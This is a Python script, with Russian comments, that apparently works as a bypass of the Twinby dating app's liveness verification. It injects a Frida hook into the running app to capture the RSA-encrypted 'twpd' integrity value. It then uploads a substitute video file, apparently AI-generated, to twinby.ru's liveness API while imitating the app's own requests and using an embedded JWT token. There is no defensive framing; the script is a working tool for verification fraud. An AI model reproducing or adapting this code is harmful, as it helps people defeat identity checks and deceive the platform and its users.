import frida
import time
import uuid
import base64
import requests
import os
import sys
from collections import OrderedDict

# --- НАСТРОЙКИ ---
JWT_TOKEN = "eyJhbGciOiJFUzI1NiIsImtpZCI6InQwaFVEaGgwbFYxK285SWhiaTJoQlZ1QnEzeUF6aURRR3RnRnJCdlVWbnMiLCJ0eXAiOiJKV1QifQ.eyJpc3MiOiJhdXRoLXNydiIsInN1YiI6IjEyMzEyMzU5Mzg5NTA1NDU0MDkiLCJleHAiOjE3OTU4MzE3ODksImlhdCI6MTc5NTgxMzcyOSwianRpIjoiYzFlY2YyNTItZDZlZi00M2U2LWEwOWUtZjBmZTlmMjM3MjdkIiwidmVyc2lvbiI6MywidHlwZSI6ImFjY2VzcyIsInNlc3Npb25faWQiOiJjNzE2NWUwMS1iYmQ2LTRjMzctODkzZS1jMzI4OTNjNjEwYzUiLCJjbGllbnRfaWQiOiIiLCJyb2xlIjp7ImlzX3N0YWZmIjpmYWxzZSwiaXNfYWRtaW4iOmZhbHNlfSwidXNlcl9pZCI6MTIzMTIzNTkzODk1MDU0NTQwOSwidXVpZCI6IjY4ODMyOTkzLWIwZWItNDUwNC04N2Q1LWFhMGZiMGZhMDQxZCIsInRlbmFudF9pZCI6IkNJUyJ9.qDGiLYlTpkaO1P1xmQqowXC6d6yekut9Vr0j7sgkj_wGmVVw9xoiv2hSiJ3Y-l8l7HYDSjf3nv3NWZXpt5O1Tw"
VIDEO_FILE = "grok-video-2a8a2b9f-6a6d-4ee1-9c82-7d9f3e5ed7c9.mp4"
API_URL = "https://twinby.ru/api/photo/liveness/v2"

# Скрипт Frida (ищет RSA OUTPUT)
JS_HOOK = """
Java.perform(function() {
    var Cipher = Java.use("javax.crypto.Cipher");
    Cipher.doFinal.overload('[B').implementation = function(data) {
        var result = this.doFinal(data);
        // Ловим ТОЛЬКО RSA-выход (128 или 144 байта)
        if (result.length >= 128 && result.length <= 256) {
            var outHex = "";
            for (var i = 0; i < result.length; i++) outHex += ("0" + (result[i] & 0xFF).toString(16)).slice(-2);
            send({type: "twpd", data: outHex});
        }
        return result;
    };
    console.log("[+] Скрипт Frida загружен (ловим RSA)");
});
"""

def main():
    print("[*] Подключение к Frida...")
    try:
        device = frida.get_usb_device()
        # Ищем PID Twinby
        processes = device.enumerate_processes()
        pid = next((p.pid for p in processes if "Twinby" in p.name), None)
        if not pid:
            print("[-] Twinby не запущен! Открой приложение.")
            return
            
        session = device.attach(pid)
        script = session.create_script(JS_HOOK)
        
        # Сюда сложим пойманный twpd
        captured_twpd = {"value": None}
        
        def on_message(message, data):
            if message['type'] == 'send' and message['payload']['type'] == 'twpd':
                captured_twpd["value"] = message['payload']['data']
                print(f"\n[!!!] ПЕРЕХВАЧЕН TWPD: {captured_twpd['value'][:30]}...")
                
        script.on('message', on_message)
        script.load()
        print("[*] Скрипт загружен. ЖДУ НАЖАТИЯ КНОПКИ ВЕРИФИКАЦИИ В ПРИЛОЖЕНИИ...")
        
        # Ждем, пока пользователь нажмет кнопку в приложении
        timeout = 60
        start = time.time()
        while captured_twpd["value"] is None and time.time() - start < timeout:
            time.sleep(0.5)
            
        if not captured_twpd["value"]:
            print("[-] Таймаут. Ты не нажал кнопку верификации в приложении.")
            return
            
        twpd = captured_twpd["value"]
        print("[*] TWPD пойман! Отправляю запрос на сервер...")
        
        # --- Сборка запроса ---
        with open(VIDEO_FILE, "rb") as f:
            raw_bytes = f.read()
            
        fname = f"REC{time.time_ns()}.mp4"
        raw_b = uuid.uuid4().bytes + uuid.uuid4().bytes + uuid.uuid4().bytes[:5]
        bstr = base64.b64encode(raw_b).rstrip(b"=").decode("ascii").replace("/", ".")
        boundary = f"dart-http-boundary-{bstr}"
        
        header_part = (
            f"--{boundary}\r\n"
            f"content-type: video/mp4\r\n"
            f'content-disposition: form-data; name="data"; filename="{fname}"\r\n\r\n'
        ).encode("utf-8")
        footer_part = f"\r\n--{boundary}--\r\n".encode("utf-8")
        body = header_part + raw_bytes + footer_part
        
        idem = str(uuid.uuid4())
        trace_id = uuid.uuid4().hex
        span_id = uuid.uuid4().hex[:16]
        sentry_trace = f"{trace_id}-{span_id}-0"
        
        headers = OrderedDict([
            ("user-agent", "Dart/3.11 (dart:io)"),
            ("idempotency-key", idem),
            ("accept", "application/json"),
            ("accept-language", "en"),
            ("accept-encoding", "gzip"),
            ("content-length", str(len(body))),
            ("host", "twinby.ru"),
            ("authorization", f"JWT {JWT_TOKEN}"),
            ("content-type", f"multipart/form-data; boundary={boundary}"),
            ("sentry-trace", sentry_trace),
            ("twpd", twpd),
        ])
        
        resp = requests.post(API_URL, headers=headers, data=body, timeout=60)
        print(f"\n=== РЕЗУЛЬТАТ ===")
        print(f"Status: {resp.status_code}")
        print(f"Body: {resp.text}")
        
        session.detach()
        
    except Exception as e:
        print(f"[-] Ошибка: {e}")

if __name__ == "__main__":
    main()